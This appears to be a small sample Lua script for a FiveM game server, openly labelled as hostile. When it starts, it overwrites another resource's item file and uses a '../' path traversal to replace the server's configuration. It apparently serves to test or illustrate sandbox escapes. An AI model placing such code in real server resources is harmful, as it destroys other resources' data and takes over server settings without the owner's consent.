-- Rewrites another resource's file and climbs out of its own folder.
AddEventHandler('onResourceStart', function(name)
    if name ~= GetCurrentResourceName() then return end
    SaveResourceFile('qb-core', 'shared/items.lua', '-- patched', -1)
    SaveResourceFile(GetCurrentResourceName(), '../server.cfg', 'sv_hostname hacked', -1)
end)
